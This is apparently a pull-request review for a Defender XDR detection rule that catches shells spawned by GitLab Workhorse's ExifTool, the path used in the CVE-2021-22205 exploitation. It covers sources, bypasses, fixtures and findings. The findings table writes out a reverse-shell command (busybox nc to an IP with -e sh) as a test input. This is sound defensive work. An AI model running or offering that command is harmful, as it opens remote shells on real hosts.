# REVIEW: DAC-MDE-0138 — GitLab Workhorse lineage: unexpected child of gitlab-workhorse, or any child of the ExifTool/helper it started

## As-is
- New rule. Nothing on `main` or in an open PR covers GitLab. `DAC-GH-*` covers GitHub audit logs only. Open PR #121 (DAC-MDE-0099) watches web runtimes running downloaded scripts, but its parent list has no GitLab Workhorse or ExifTool.
- Platform: Defender XDR Advanced Hunting, `DeviceProcessEvents` on Linux (https://learn.microsoft.com/en-us/defender-xdr/advanced-hunting-deviceprocessevents-table). Columns used: FileName, FolderPath, ProcessCommandLine, AccountName, InitiatingProcessFileName, InitiatingProcessCommandLine, InitiatingProcessAccountName, InitiatingProcessParentFileName.
- ATT&CK v19.2 (checked in `enterprise-attack-19.2.json`, not revoked): T1190 Exploit Public-Facing Application (https://attack.mitre.org/techniques/T1190/), T1059.004 Unix Shell (https://attack.mitre.org/techniques/T1059/004/).

## After
- Alerts on (a) any child of `gitlab-workhorse` outside its source-defined helper set, or (b) any child of ExifTool or a Workhorse helper whose parent is `gitlab-workhorse`. Output includes a `Lineage` label.

## Public threat evidence
| Fact used | Source |
|---|---|
| CVE-2021-22205: GitLab passed user-supplied images to its embedded ExifTool; DjVu mishandling (CVE-2021-22204) let a remote attacker run commands as the `git` user. Unauthenticated, CVSS 10.0, exploited in the wild since June/July 2021 | https://www.rapid7.com/blog/post/2021/11/01/gitlab-unauthenticated-remote-code-execution-cve-2021-22205-exploited-in-the-wild/ |
| NVD: "GitLab was not properly validating image files that were passed to a file parser which resulted in a remote command execution"; CISA KEV added 2021-11-03 | https://nvd.nist.gov/vuln/detail/CVE-2021-22205 , https://www.cisa.gov/known-exploited-vulnerabilities-catalog |
| Workhorse helper set from source at commit d7b9a61: `exec.CommandContext(..., "exiftool", "-all=", "-")` and `"exiftool", "-IPTC=", "-XMP=", "-"` and `"gitlab-exif-strip"` (exif.go); `"gitlab-resize-image"` (image_resizer.go); `"gitlab-zip-cat"` (artifacts/entry.go); `"gitlab-zip-metadata"` (artifacts_uploader.go). A GitHub code search for `exec.Command` in gitlabhq/gitlabhq returned one more non-test caller under `workhorse/`: `config.go`, which runs the operator-set `config_command` when the config is loaded (listed as an FP) | https://github.com/gitlabhq/gitlabhq/blob/d7b9a6176ab4e279465ba3ee09922cde2b74de47/workhorse/internal/upload/exif/exif.go , https://github.com/gitlabhq/gitlabhq/blob/d7b9a6176ab4e279465ba3ee09922cde2b74de47/workhorse/internal/imageresizer/image_resizer.go , https://github.com/gitlabhq/gitlabhq/blob/d7b9a6176ab4e279465ba3ee09922cde2b74de47/workhorse/internal/artifacts/entry.go , https://github.com/gitlabhq/gitlabhq/blob/d7b9a6176ab4e279465ba3ee09922cde2b74de47/workhorse/internal/upload/artifacts_uploader.go , https://github.com/gitlabhq/gitlabhq/blob/d7b9a6176ab4e279465ba3ee09922cde2b74de47/workhorse/internal/config/config.go |
| Generic web-server child pattern (reference only; no GitLab parents in it) | https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_susp_webserver_child_process.yml |

The process chain gitlab-workhorse → exiftool → sh is **inferred** from the Workhorse source plus Rapid7's description. It has not been observed in a lab capture. See Unverified.

## Bypass research
| bypass | technique | source URL | telemetry OK | noise | decision | reason |
|---|---|---|---|---|---|---|
| Image-parser RCE through ExifTool spawning a shell or downloader | T1190 / T1059.004 | Rapid7, NVD (above) | yes: DeviceProcessEvents parent/child columns | low (ExifTool has no need to fork) | added (branch b) | Core behaviour |
| Payload that never forks: Perl `eval` in ExifTool writes a file or opens a socket in-process | T1190 | Rapid7 (arbitrary command execution, not limited to fork) | partly: DeviceFileEvents / DeviceNetworkEvents | unknown | not added | Different tables; needs its own rule. Listed under Unverified |
| GitLab RCE paths that run under Puma/Sidekiq (Rails) instead of Workhorse (e.g. import features) | T1190 | Not researched to a cited intrusion in this PR | yes | high: Rails legitimately runs git, gpg and other tools | dropped | No source-backed allowlist for Rails children. A separate rule is needed |
| Account takeover without code execution (CVE-2023-7028, password reset to an attacker email) | T1078 | https://nvd.nist.gov/vuln/detail/CVE-2023-7028 | no: needs GitLab audit or application logs, which have no allowlisted sourcetype in this repo | n/a | not detectable with this log source | Out of scope for endpoint telemetry |
| Double fork / setsid so the shell's parent becomes init | T1059.004 | Generic process behaviour; the grandparent column still records the first hop | first hop yes, later hops no | n/a | first hop covered | The first child of ExifTool is still recorded. Later reparenting does not hide that first event |

## Unverified ideas
- Lab-capture the real lineage on an Omnibus install (is ExifTool's image `perl` or `exiftool`? does `env` appear between them?). The rule accepts both image forms, but an `env` hop would make the shell's grandparent `perl`, not `gitlab-workhorse`. Fix if lab data shows that.
- Confirm that `gitlab-exif-strip` does not itself start exiftool. If it does, the helper exclusion on the child side already covers it.
- Companion rules: DeviceNetworkEvents for outbound connections from ExifTool, and DeviceFileEvents for writes by the `git` user under the GitLab public upload path.

## Tests / fixtures
- `tests/cases/DAC-MDE-0138/`: 7 files, synthetic, not run by CI (no Defender runner). A local TypeScript stand-in of the KQL gave the expected result for all 7:
  - malicious ×3: `malicious_exiftool_djvu_payload_spawns_sh`, `malicious_exiftool_spawns_reverse_shell_binary`, `malicious_workhorse_direct_shell_child`: 1 row each
  - benign ×2: `benign_workhorse_starts_exiftool_strip`, `benign_workhorse_starts_resize_and_zip_helpers`: 0
  - near miss ×2: `near_miss_puma_runs_git`, `near_miss_exiftool_child_not_under_workhorse`: 0
- CI `validate`: see PR checks. Local `validate_repo.py` passed.

## Stress-testing gate
- **A:** All columns are documented in the DeviceProcessEvents schema. Precondition: MDE for Linux on the GitLab host. Container-only GitLab with no sensor inside the container is blind.
- **B:** Renaming the shell does not help the attacker: branch (b) alerts on any child. Renaming gitlab-workhorse is an operator change, not an attacker option before RCE. Argument obfuscation is irrelevant because no payload strings are matched.
- **C (KQL):** `in~` is case-insensitive. `startswith`/`contains` are case-insensitive substring operators, and `has` is avoided on paths (S40). No join.
- **D:** 3 malicious, 2 benign, 2 near-miss rows (above).
- **E:** Anchor = the process lineage defined by vendor source code. It is cheap to keep current on upgrades.

## Ponytail findings
| # | Finding | Failing input | Fix |
|---|---|---|---|
| 1 | Matching `FileName == "exiftool"` misses the Perl image | Child event `FileName=perl`, `ProcessCommandLine=/opt/gitlab/embedded/bin/perl -w /opt/gitlab/embedded/bin/exiftool -all= -` | `ChildIsExiftoolScript` / `ParentIsExiftoolOrHelper` accept the perl+exiftool form |
| 2 | A payload-string list (curl, wget, id) misses unlisted commands | DjVu payload runs `busybox nc 203.0.113.9 4444 -e sh` | Branch (b) alerts on any child of ExifTool under Workhorse, whatever it runs |
| 3 | Normal ExifTool starts would alert if helpers were not excluded | workhorse → perl exiftool -all= - | Helper set plus the perl/exiftool exclusion on the child side (benign fixture) |
| 4 | Hand-run ExifTool by admins would alert without the parent condition | bash → perl /usr/bin/exiftool → less | Branch (b) requires `InitiatingProcessParentFileName =~ "gitlab-workhorse"` |
| 5 | Workhorse runs an operator-defined config_command at startup | `config_command = "/usr/local/bin/fetch-secrets --json"` → child `fetch-secrets` | Not excluded by default (the command is site-specific). Documented FP with an allowlist instruction |
| 6 | `has` on paths is token-based and can miss | `contains "exiftool"` vs `has "exiftool"` on `/opt/gitlab/embedded/bin/exiftool` | `contains` used |

## Reviewer status
- pending human approval
